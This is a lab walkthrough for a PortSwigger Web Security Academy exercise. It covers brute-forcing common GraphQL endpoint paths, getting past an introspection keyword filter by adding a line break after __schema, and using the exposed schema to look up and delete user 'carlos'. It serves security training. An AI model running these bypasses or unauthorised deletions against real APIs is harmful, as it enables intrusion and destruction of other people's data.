---
title: "GraphQL Cached Endpoint Discovery | PortSwigger"
description: >-
  GraphQL Cached Endpoint Discovery notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: diagram-project
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# GraphQL Cached Endpoint Discovery

### Finding a Hidden GraphQL Endpoint

{% embed URL="https://portswigger.net/web-security/GraphQL/lab-GraphQL-find-the-endpoint" %}

**Lab Background**

The user management features of this lab are based on a GraphQL **hidden** endpoint. /
It is not possible to discover this simply by navigating the site, and **PlotQL** defence mechanisms are in place.

**Objective:**

* Identify hidden GraphQL endpoint
* Delete user **carlos**

<figure><img src="../../.gitbook/assets/{7B7755F0-1391-4EA8-AFFE-5575F196C609}.png" alt=""><figcaption></figcaption></figure>

**Reconnaissance initiale**

By navigating the application normally, no visible clues reveal the use of GraphQL. /
It is therefore necessary to manually test the most common GraphQL paths.

**Testing Common GraphQL Routes**

The following routes are tested

```bash
/graphql
/graphiql
/v1/graphql
/v2/graphql
/v3/graphql
/v1/graphiql
/v2/graphiql
/v3/graphiql
/playground
/v1/playground
/v2/playground
/v3/playground
/api/v1/playground
/api/v2/playground
/api/v3/playground
/console
/api/graphql
/api/graphiql
/explorer
/api/v1/graphql
/api/v2/graphql
/api/v3/graphql
/api/v1/graphiql
/api/v2/graphiql
/api/v3/graphiql
```

The route **`/api`** responds with the following message:

```bash
"Query not present"
```

This clearly indicates the presence of an active GraphQL endpoint.

<figure><img src="../../.gitbook/assets/{CDFC045F-E196-429C-97E0-31B3EF5A9190}.png" alt=""><figcaption></figcaption></figure>

**Verification of introspection filtering**

A simple introspection request is sent via URL:

```bash
api?query={__schema{types{name}}}
```

Server response:

`GraphQL introspection is not allowed, but the query contained __schema or __type`

<figure><img src="../../.gitbook/assets/{B2D6713E-D711-426A-89D7-833C9A581C30}.png" alt=""><figcaption></figcaption></figure>

The same blocking occurs when sending a complete introspection request via Burp or GraphiQL.

{% code overflow="wrap" %}
```bash
query IntrospectionQuery {
    __schema {
        queryType {
            name
        }
        mutationType {
            name
        }
        subscriptionType {
            name
        }
        types {
            ...FullType
        }
        directives {
            name
            description
            locations
            args {
                ...InputValue
            }
        }
    }
}

fragment FullType on __Type {
    kind
    name
    description
    fields(includeDeprecated: true) {
        name
        description
        args {
            ...InputValue
        }
        type {
            ...TypeRef
        }
        isDeprecated
        deprecationReason
    }
    inputFields {
        ...InputValue
    }
    interfaces {
        ...TypeRef
    }
    enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
        deprecationReason
    }
    possibleTypes {
        ...TypeRef
    }
}

fragment InputValue on __InputValue {
    name
    description
    type {
        ...TypeRef
    }
    defaultValue
}

fragment TypeRef on __Type {
    kind
    name
    ofType {
        kind
        name
        ofType {
            kind
            name
            ofType {
                kind
                name
            }
        }
    }
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{49FFC8B7-B8D7-4FCA-AF44-0E83D2555692}.png" alt=""><figcaption></figcaption></figure>

**Contouring the blocking of introspection**

To bypass the keywords-based filtering `__schema` and `__type`, a **line drop** is added before the opening brace:

```graphql
__schema
     {
```

This slight modification allows the request to be accepted and processed by the server.

<figure><img src="../../.gitbook/assets/{3C57BF1F-0427-4631-842C-A5A979D02905}.png" alt=""><figcaption></figcaption></figure>

**Analysis of the GraphQL diagram**

Once introspection is accepted, discovered requests are sent to **sitemap** to be analyzed more easily.

<figure><img src="../../.gitbook/assets/{78F1AC95-71FB-4567-A71A-A6C009C9C7DF}.png" alt=""><figcaption></figcaption></figure>

Two important requests are identified.

<figure><img src="../../.gitbook/assets/{E565331A-0232-46D7-9169-A079C11F3C8F}.png" alt=""><figcaption></figcaption></figure>

**Recovery of a user by ID**

Request to obtain the user name from its identifier:

```graphql
query($id: Int!) {
  getUser(id: $id) {
    id
    username
  }
}
```

By providing the following ID:

```json
{
    "id":3
}
```

It is identified that the user with the ID **3** corresponds to **carlos**.

<figure><img src="../../.gitbook/assets/{ECA5D49B-79B2-4930-A0DE-2D3A89D84B8B}.png" alt=""><figcaption></figcaption></figure>

**Deletion of the carlos user**

A transfer removes a user from the organization:

```graphql
mutation($input: DeleteOrganizationUserInput) {
  deleteOrganizationUser(input: $input) {
    user {
      id
      username
    }
  }
}
```

Payload used:

```graphql
{
  "input": {
    "id": 3
  }
}
```

The user **carlos** is then successfully deleted.

<figure><img src="../../.gitbook/assets/{166EBBF3-2428-4BF1-B444-A723BC4D058E}.png" alt=""><figcaption></figcaption></figure>
